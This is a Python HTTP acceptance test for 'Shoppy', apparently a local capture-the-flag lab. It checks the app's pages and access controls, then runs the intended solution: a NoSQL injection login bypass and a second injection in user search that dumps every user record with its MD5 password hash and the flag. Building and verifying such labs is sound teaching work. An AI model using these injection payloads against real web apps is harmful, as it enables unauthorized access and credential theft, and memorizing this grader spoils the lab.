#!/usr/bin/env python3
"""HTTP acceptance tests for Shoppy's Web-only scope."""
from __future__ import annotations

import hashlib
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def make_client(follow_redirects: bool = True):
    cj = CookieJar()
    handlers = [urllib.request.HTTPCookieProcessor(cj)]
    if not follow_redirects:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers), cj


def fetch(opener, url: str, method: str = "GET", data: bytes | None = None, headers: dict | None = None):
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as err:
        return err.code, dict(err.headers), err.read().decode("utf-8", errors="replace")


def main() -> None:
    base_url = os.environ.get("SHOPPY_URL", "http://127.0.0.1:18080").rstrip("/")
    manifest_path = Path(os.environ.get("MANIFEST_PATH", "labs/shoppy/flags/manifest.json"))
    challenge_path = Path(os.environ.get("CHALLENGE_PATH", "challenges/shoppy/Shoppy 电商后台.md"))

    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    release_path = Path("labs/shoppy/flags/releases") / (manifest["version"] + ".json")
    release = json.loads(release_path.read_text(encoding="utf-8"))
    assert manifest == release, "release manifest differs from current manifest"
    assert manifest["lab"] == "shoppy", "Manifest belongs to a different Lab"
    assert len(manifest["flags"]) == 1 and manifest["flags"][0]["id"] == "web", "unexpected Flag scope"
    expected_flag = manifest["flags"][0]["value"]

    challenge = challenge_path.read_text(encoding="utf-8")
    quiz_answers = re.findall(r'^answer: "([^"]+)"$', challenge, flags=re.MULTILINE)
    assert quiz_answers.count(expected_flag) == 1, "Challenge Flag answer does not match Manifest exactly once"
    assert "TTP{default" not in challenge, "placeholder Flag remains in Challenge"

    opener, _ = make_client()
    status, _, body = fetch(opener, f"{base_url}/healthz")
    assert status == 200 and '"mongodb":"ok"' in body.replace(" ", ""), f"healthz failed: {status} {body}"

    status, _, body = fetch(opener, f"{base_url}/")
    assert status == 200 and "Shoppy Wait Page" in body, f"GET / failed: {status}"
    assert "SHOPPY" in body and "Shoppy beta coming soon" in body, "original wait-page content missing"
    assert 'id="countdown"' in body, "original countdown element missing"
    assert expected_flag not in body, "Flag leaked on public landing page"

    for asset in ("/css/shoppy.css", "/js/jquery.js", "/js/jquery.countdown.min.js", "/js/plugins.js", "/js/main.js", "/images/mountain-scene.svg"):
        st, _, _ = fetch(opener, f"{base_url}{asset}")
        assert st == 200, f"static asset {asset} failed: {st}"

    no_redir, _ = make_client(follow_redirects=False)
    for protected in ("/admin", "/admin/search-users"):
        st, hdrs, _ = fetch(no_redir, f"{base_url}{protected}")
        assert st == 302 and hdrs.get("Location", "").endswith("/login"), f"{protected} should redirect to /login, got {st}"

    st, hdrs, _ = fetch(no_redir, f"{base_url}/exports/export-search.json")
    assert st == 302 and hdrs.get("Location", "").endswith("/login"), "anonymous export request should redirect to login"

    # Normal authenticated business flow: product listing and a single-user export.
    normal, _ = make_client()
    login = urllib.parse.urlencode({"username": "josh", "password": "remembermethisway"}).encode()
    st, _, body = fetch(normal, f"{base_url}/login", method="POST", data=login)
    assert st == 200 and "Products of Shoppy App" in body, "normal user login failed"

    expected_products = {
        "PC": "1145$",
        "Smartphone": "200$",
        "Backpack": "30$",
        "Jacket": "20$",
        "Ventilator": "2$",
        "Controller": "15$",
    }
    for name, price in expected_products.items():
        assert name in body and price in body, f"missing original product row: {name} / {price}"
    assert "Add Pre-launch Product" not in body and "Notify Me" not in body, "invented business feature remains"

    st, _, body = fetch(normal, f"{base_url}/admin/search-users?username=admin")
    assert st == 200 and "Download export" in body, "normal single-user search failed"
    anonymous, _ = make_client(follow_redirects=False)
    st, hdrs, _ = fetch(anonymous, f"{base_url}/exports/export-search.json")
    assert st == 302 and hdrs.get("Location", "").endswith("/login"), "anonymous user downloaded a generated export"
    st, _, _ = fetch(anonymous, f"{base_url}/admin/search-users/export")
    assert st == 404, "non-original export route should not exist"

    st, hdrs, raw = fetch(normal, f"{base_url}/exports/export-search.json")
    assert st == 200, f"authenticated export failed: {st}"
    assert "attachment" in hdrs.get("Content-Disposition", "").lower(), "export is not served as an attachment"
    assert "no-store" in hdrs.get("Cache-Control", "").lower(), "export response is cacheable"
    admin_export = json.loads(raw)
    assert len(admin_export) == 1 and admin_export[0]["username"] == "admin", "normal export should contain only admin"
    assert admin_export[0]["_id"] == "62db0e93d6d6a999a66ee67a", "admin ObjectId mismatch"
    assert admin_export[0]["password"] == "23c6877d9e2b564ef8b32c3a23de27b2", "original admin hash mismatch"

    # External player path: NoSQLi authentication bypass -> NoSQLi user search -> TTP Web Flag.
    attacker, _ = make_client()
    bypass = urllib.parse.urlencode({
        "username": "admin' || 'a'=='a",
        "password": "not-the-password",
    }).encode()
    st, _, body = fetch(attacker, f"{base_url}/login", method="POST", data=bypass)
    assert st == 200 and "Products of Shoppy App" in body, "NoSQLi authentication bypass failed"

    dump_query = urllib.parse.quote("' || '1'=='1")
    st, _, body = fetch(attacker, f"{base_url}/admin/search-users?username={dump_query}")
    assert st == 200 and "Download export" in body, f"NoSQLi user search failed: {st}"
    st, _, export_raw = fetch(attacker, f"{base_url}/exports/export-search.json")
    assert st == 200, f"failed to fetch authenticated export: {st}"
    exported = json.loads(export_raw)
    assert len(exported) == 2, f"expected 2 user records, got {len(exported)}"

    by_user = {user["username"]: user for user in exported}
    assert set(by_user) == {"admin", "josh"}, "exported usernames differ from original Shoppy data"
    assert by_user["josh"]["_id"] == "62db0e93d6d6a999a66ee67b", "josh ObjectId mismatch"
    assert by_user["josh"]["password"] == hashlib.md5(b"remembermethisway").hexdigest(), "josh MD5 hash mismatch"
    assert expected_flag in by_user["josh"].get("notes", ""), "TTP-only Web Flag missing from josh record"

    print("ALL_SHOPPY_HTTP_TESTS_PASSED")


if __name__ == "__main__":
    try:
        main()
    except AssertionError as exc:
        print(f"TEST_FAILED: {exc}", file=sys.stderr)
        sys.exit(1)
